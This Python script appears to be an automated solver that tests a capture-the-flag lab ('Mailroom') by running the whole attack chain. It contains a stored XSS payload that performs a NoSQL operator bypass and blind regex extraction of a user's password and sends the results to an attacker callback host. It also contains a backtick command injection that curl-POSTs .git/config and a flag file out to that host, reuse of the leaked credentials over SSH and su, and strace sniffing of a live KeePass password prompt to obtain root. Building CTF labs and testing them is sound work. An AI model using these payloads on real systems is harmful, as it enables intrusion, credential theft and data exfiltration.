#!/usr/bin/env python3
"""External-player acceptance for Mailroom Web and Root Challenges."""
import ast
import http.server
import os
import re
import shlex
import threading
import time
import urllib.parse

import paramiko
import requests

TARGET = os.environ.get("TARGET", "target")
CHALLENGE = os.environ.get("CHALLENGE", "root")
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
CALLBACK_PORT = 8081
CALLBACK = {}
EVENTS = {
    "operator": threading.Event(),
    "password": threading.Event(),
    "gitconfig": threading.Event(),
    "webflag": threading.Event(),
}
LOCK = threading.Lock()


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        kind = query.get("kind", [""])[0]
        if kind in EVENTS:
            with LOCK:
                CALLBACK[kind] = query.get("value", [""])[0]
            EVENTS[kind].set()
        self.send_response(204)
        self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        kind = "webflag" if self.path.rstrip("/") == "/webflag" else "gitconfig"
        with LOCK:
            CALLBACK[kind] = body.decode("utf-8", errors="replace").strip()
        EVENTS[kind].set()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def wait_for(event, label, timeout=240):
    if not event.wait(timeout):
        raise AssertionError("Timed out waiting for " + label)


_CHANNEL_BUFFERS = {}


def receive_until(channel, needle, timeout=20):
    # Preserve bytes after the matched prompt; Paramiko may return both the
    # prompt and the next command's output in a single recv() call.
    buffer = _CHANNEL_BUFFERS.setdefault(id(channel), bytearray())
    marker = needle.encode("utf-8").lower()
    deadline = time.time() + timeout

    while time.time() < deadline:
        position = buffer.lower().find(marker)
        if position >= 0:
            end = position + len(marker)
            matched = bytes(buffer[:end])
            del buffer[:end]
            return matched.decode("utf-8", errors="replace")

        if channel.recv_ready():
            buffer.extend(channel.recv(65535))
        else:
            time.sleep(0.1)

    output = bytes(buffer).decode("utf-8", errors="replace")
    raise AssertionError("Timed out waiting for " + repr(needle) + "; output=" + output[-3000:])


def receive_available(channel):
    """Drain both preserved bytes and currently available channel data."""
    buffer = _CHANNEL_BUFFERS.setdefault(id(channel), bytearray())
    output = bytearray(buffer)
    buffer.clear()
    while channel.recv_ready():
        output.extend(channel.recv(65535))
    return output.decode("utf-8", errors="replace")


def extract_master_password(trace):
    # strace renders the original kpcli backspace as an octal escape such as
    # \10. Decode each read(0, ...) C string and apply terminal erase
    # semantics instead of searching the raw trace for a clean hex substring.
    typed = bytearray()
    saw_backspace = False
    for line in trace.splitlines():
        match = re.search(r'read\(0,\s*("(?:\\.|[^"\\])*")', line)
        if not match:
            continue
        try:
            chunk = ast.literal_eval(match.group(1))
        except (SyntaxError, ValueError):
            continue
        if not isinstance(chunk, str):
            continue
        for value in chunk.encode("utf-8"):
            if value in (0x08, 0x7f):
                saw_backspace = True
                if typed:
                    typed.pop()
            elif value in (0x0a, 0x0d):
                candidate = typed.decode("utf-8", errors="replace")
                if saw_backspace and re.fullmatch(r"[0-9a-f]{24}", candidate):
                    return candidate
                typed.clear()
                saw_backspace = False
            else:
                typed.append(value)

    candidate = typed.decode("utf-8", errors="replace")
    if saw_backspace and re.fullmatch(r"[0-9a-f]{24}", candidate):
        return candidate
    return None


def ssh_connect(password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        TARGET,
        username="tristan",
        password=password,
        timeout=20,
        banner_timeout=20,
        auth_timeout=20,
        look_for_keys=False,
        allow_agent=False,
    )
    return client


def ssh_command(client, command, timeout=30):
    stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
    output = stdout.read().decode("utf-8", errors="replace")
    error = stderr.read().decode("utf-8", errors="replace")
    status = stdout.channel.recv_exit_status()
    if status != 0:
        raise AssertionError("Remote command failed: " + command + "\n" + output + error)
    return output


def recover_master_password(shell):
    # The original automation starts kpcli periodically as Matthew. Wait for
    # the current Perl process to end, then attach to the next one while it is
    # paused at the real KeePass password prompt.
    #
    # The prompt is held for eight seconds by kpcli_watch.py, so a single
    # strace attach is sufficient when we wait for the next process rather
    # than repeatedly attaching to an already-running session.
    shell.send("stty -echo\n")
    time.sleep(0.2)
    receive_available(shell)

    shell.send(
        "while pidof perl >/dev/null 2>&1; do sleep 0.2; done; "
        "pid=''; "
        "while [ -z \"$pid\" ]; do "
        "pid=$(pidof perl | awk '{print $1}'); sleep 0.1; "
        "done; "
        "echo MAILROOM_KPCLI_PID=$pid; "
        "timeout -s INT 15s strace -f -e trace=read -s 8192 "
        "-p \"$pid\" -o /home/matthew/kpcli.out || true; "
        "grep 'read(0,' /home/matthew/kpcli.out || true; "
        "echo MAILROOM_TRACE_DONE\n"
    )
    output = receive_until(shell, "MAILROOM_TRACE_DONE", timeout=240)
    shell.send("stty echo\n")
    time.sleep(0.2)
    receive_available(shell)

    password = extract_master_password(output)
    if not password:
        trace_lines = "\n".join(line for line in output.splitlines() if "read(0," in line)
        raise AssertionError(
            "strace attached to the next live kpcli process but did not capture "
            "the KeePass password; read trace=" + trace_lines[-3000:]
        )
    print("[PASS] strace captured and correctly interpreted the KeePass backspace sequence", flush=True)
    return password


def main():
    callback = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    threading.Thread(target=callback.serve_forever, daemon=True).start()

    base = "http://" + TARGET
    public_headers = {"Host": "mailroom.ttp"}
    for path in ["/", "/about.php", "/services.php", "/status.php", "/contact.php", "/health.php"]:
        response = requests.get(base + path, headers=public_headers, timeout=20)
        assert response.status_code == 200, (path, response.status_code)
    assert b"Tristan" in requests.get(base + "/about.php", headers=public_headers, timeout=20).content

    invalid = requests.post(base + "/contact.php", headers=public_headers, data={}, timeout=20)
    assert invalid.status_code == 400, invalid.status_code
    print("[PASS] Public business pages, MongoDB health and contact validation")

    git_headers = {"Host": "git.mailroom.ttp"}
    git_page = requests.get(base + "/", headers=git_headers, timeout=20)
    assert git_page.status_code == 200, git_page.status_code
    repository = requests.get(base + "/api/v1/repos/matthew/staffroom", headers=git_headers, timeout=20)
    assert repository.status_code == 200, repository.status_code
    assert repository.json().get("full_name") == "matthew/staffroom", repository.text
    staff_external = requests.get(
        base + "/",
        headers={"Host": "staff-review-panel.mailroom.ttp"},
        timeout=20,
    )
    assert staff_external.status_code == 403, staff_external.status_code
    print("[PASS] Gitea is publicly reachable; staff review panel rejects external clients")

    endpoint = "http://staff-review-panel.mailroom.ttp/auth.php"
    callback_url = "http://attacker:8081/callback"
    script = (
        "<script>(async function(){"
        "const endpoint=" + repr(endpoint) + ";"
        "const callback=" + repr(callback_url) + ";"
        "async function post(body){"
        "const response=await fetch(endpoint,{method:'POST',credentials:'include',"
        "headers:{'Content-Type':'application/x-www-form-urlencoded'},body:body});"
        "return await response.text();}"
        "const bypass=await post('email%5B%24ne%5D=attacker%40example.test&password%5B%24ne%5D=wrong');"
        "if(bypass.includes('Check your inbox'))"
        "fetch(callback+'?kind=operator&value=confirmed',{mode:'no-cors'});"
        "let password='';const chars='0123456789abcdef';"
        "for(let pos=0;pos<12;pos++){let found=false;"
        "for(const ch of chars){"
        "const body='email='+encodeURIComponent('tristan@mailroom.ttp')+"
        "'&password%5B%24regex%5D='+encodeURIComponent('^'+password+ch+'.*');"
        "const result=await post(body);"
        "if(result.includes('Check your inbox')){password+=ch;found=true;break;}"
        "}"
        "if(!found)throw new Error('No matching password character at '+pos);"
        "}"
        "fetch(callback+'?kind=password&value='+encodeURIComponent(password),{mode:'no-cors'});"
        "})();</script>"
    )

    submitted = requests.post(
        base + "/contact.php",
        headers=public_headers,
        data={
            "name": "External QA",
            "email": "e2e@example.test",
            "title": "Mail routing inquiry",
            "message": script,
        },
        timeout=20,
    )
    assert submitted.status_code == 200, submitted.status_code
    wait_for(EVENTS["operator"], "cross-origin MongoDB operator query")
    wait_for(EVENTS["password"], "browser-side regex extraction of Tristan's password")
    tristan_password = CALLBACK["password"]
    assert re.fullmatch(r"[0-9a-f]{12}", tristan_password), tristan_password
    print("[PASS] Chromium Stored XSS, credentialed CORS/XSRF, NoSQL operator bypass and blind regex extraction")

    ssh = ssh_connect(tristan_password)
    mailbox = ssh_command(ssh, "cat /var/mail/tristan")
    tokens = re.findall(r"token=([0-9a-f]{32})", mailbox)
    assert tokens, "Tristan's local mailbox contains no staff-panel 2FA token"
    token = tokens[-1]
    login = ssh_command(
        ssh,
        "curl -sS -i -H "
        + shlex.quote("Host: staff-review-panel.mailroom.ttp")
        + " "
        + shlex.quote("http://127.0.0.1/auth.php?token=" + token),
    )
    cookie = re.search(r"(?im)^Set-Cookie:\s*PHPSESSID=([A-Za-z0-9]+)", login)
    assert cookie, login
    session_cookie = cookie.group(1)
    print("[PASS] SSH Tristan, local mailbox 2FA and staff-panel session")

    exfil_command = (
        "curl -fsS -X POST --data-binary @/var/www/staffroom/.git/config "
        "http://attacker:8081/gitconfig"
    )
    injected = chr(96) + exfil_command + chr(96)
    inspect_request = (
        "curl -sS -H "
        + shlex.quote("Host: staff-review-panel.mailroom.ttp")
        + " -H "
        + shlex.quote("Cookie: PHPSESSID=" + session_cookie)
        + " --data-urlencode "
        + shlex.quote("inquiry_id=" + injected)
        + " http://127.0.0.1/inspect.php >/dev/null"
    )
    ssh_command(ssh, inspect_request, timeout=30)
    wait_for(EVENTS["gitconfig"], "www-data command substitution and Git config exfiltration")
    git_config = CALLBACK["gitconfig"]
    git_match = re.search(
        r"url\s*=\s*http://matthew:([0-9a-f]{20})@git\.mailroom\.ttp:3000/matthew/staffroom\.git",
        git_config,
    )
    assert git_match, git_config
    matthew_password = git_match.group(1)
    print("[PASS] Staff inquiry command injection exposes the real Gitea remote credential")

    web_check = (
        "curl -fsS -X POST --data-binary @/var/www/mailroom/web.txt "
        "http://attacker:8081/webflag"
    )
    web_injected = chr(96) + web_check + chr(96)
    web_request = (
        "curl -sS -H "
        + shlex.quote("Host: staff-review-panel.mailroom.ttp")
        + " -H "
        + shlex.quote("Cookie: PHPSESSID=" + session_cookie)
        + " --data-urlencode "
        + shlex.quote("inquiry_id=" + web_injected)
        + " http://127.0.0.1/inspect.php >/dev/null"
    )
    ssh_command(ssh, web_request, timeout=30)
    wait_for(EVENTS["webflag"], "Web Flag retrieval by the staff application")
    assert CALLBACK["webflag"] == EXPECTED_WEB, CALLBACK["webflag"]
    print("[PASS] Staff application command execution retrieves the Web Flag")

    if CHALLENGE == "web":
        ssh.close()
        callback.shutdown()
        print("PASS: Mailroom Web Challenge completed from a fresh target")
        return

    shell = ssh.invoke_shell(width=160, height=42)
    receive_until(shell, "$", timeout=15)
    shell.send("su - matthew\n")
    receive_until(shell, "Password:", timeout=15)
    shell.send(matthew_password + "\n")
    receive_until(shell, "matthew@", timeout=20)
    shell.send("cat /home/matthew/user.txt\n")
    user_output = receive_until(shell, EXPECTED_USER, timeout=10)
    assert EXPECTED_USER in user_output, user_output
    receive_until(shell, "matthew@", timeout=5)
    print("[PASS] Git credential reuse reaches Matthew and the User Flag")

    if CHALLENGE == "root":
        master_password = recover_master_password(shell)
        print("[PASS] strace captures the master password from Matthew's live kpcli process")

        shell.send("kpcli\n")
        receive_until(shell, "kpcli:/>", timeout=20)
        shell.send("open /home/matthew/personal.kdbx\n")
        receive_until(shell, "Provide the master password", timeout=20)
        shell.send(master_password + "\n")
        receive_until(shell, "kpcli:/>", timeout=30)
        shell.send("cd Root\n")
        receive_until(shell, "kpcli:/Root>", timeout=10)
        shell.send("ls\n")
        listing = receive_until(shell, "kpcli:/Root>", timeout=10)
        expected_entries = [
            "food account",
            "GItea Admin account",
            "gitea database password",
            "My Gitea Account",
            "root acc",
        ]
        listing_lower = listing.lower()
        for title in expected_entries:
            assert title.lower() in listing_lower, listing
        assert "door.dash.local" in listing_lower, listing
        assert "git.mailroom.ttp" in listing_lower, listing
        print("[PASS] KeePass Root group contains all five original entries and visible URLs")
        root_index = re.search(r"(?im)^\s*(\d+)\.\s+root acc\b", listing)
        assert root_index, listing
        shell.send("show -f " + root_index.group(1) + "\n")
        entry = receive_until(shell, "kpcli:/Root>", timeout=10)
        root_match = re.search(r"(?im)^\s*Pass:\s*(\S+)", entry)
        assert root_match, entry
        root_password = root_match.group(1)
        shell.send("exit\n")
        receive_until(shell, "matthew@", timeout=10)

        shell.send("su - root\n")
        receive_until(shell, "Password:", timeout=15)
        shell.send(root_password + "\n")
        receive_until(shell, "#", timeout=20)
        shell.send("cat /root/root.txt\n")
        root_output = receive_until(shell, EXPECTED_ROOT, timeout=10)
        assert EXPECTED_ROOT in root_output, root_output
        print("[PASS] Real KeePass entry yields Root credential and Root Flag")

    shell.close()
    ssh.close()
    callback.shutdown()
    print("PASS: Mailroom " + CHALLENGE + " Challenge completed from a fresh target")


if __name__ == "__main__":
    main()
